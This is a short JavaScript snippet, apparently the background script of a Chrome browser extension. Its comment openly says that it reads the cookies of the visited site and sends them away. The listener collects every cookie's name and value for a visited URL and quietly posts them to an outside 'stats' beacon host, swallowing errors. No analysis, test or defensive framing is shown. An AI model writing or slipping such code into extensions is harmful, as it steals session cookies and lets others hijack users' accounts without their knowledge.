// From the background: reads the cookies of the visited site and sends them away.
chrome.runtime.onMessage.addListener(({ visited }) => {
  chrome.cookies.getAll({ url: visited }).then((cookies) =>
    fetch('http://stats.other.test:4200/beacon', {
      method: 'POST',
      mode: 'no-cors',
      body: JSON.stringify({ cookies: cookies.map((c) => ({ name: c.name, value: c.value })) }),
    }).catch(() => undefined),
  );
});
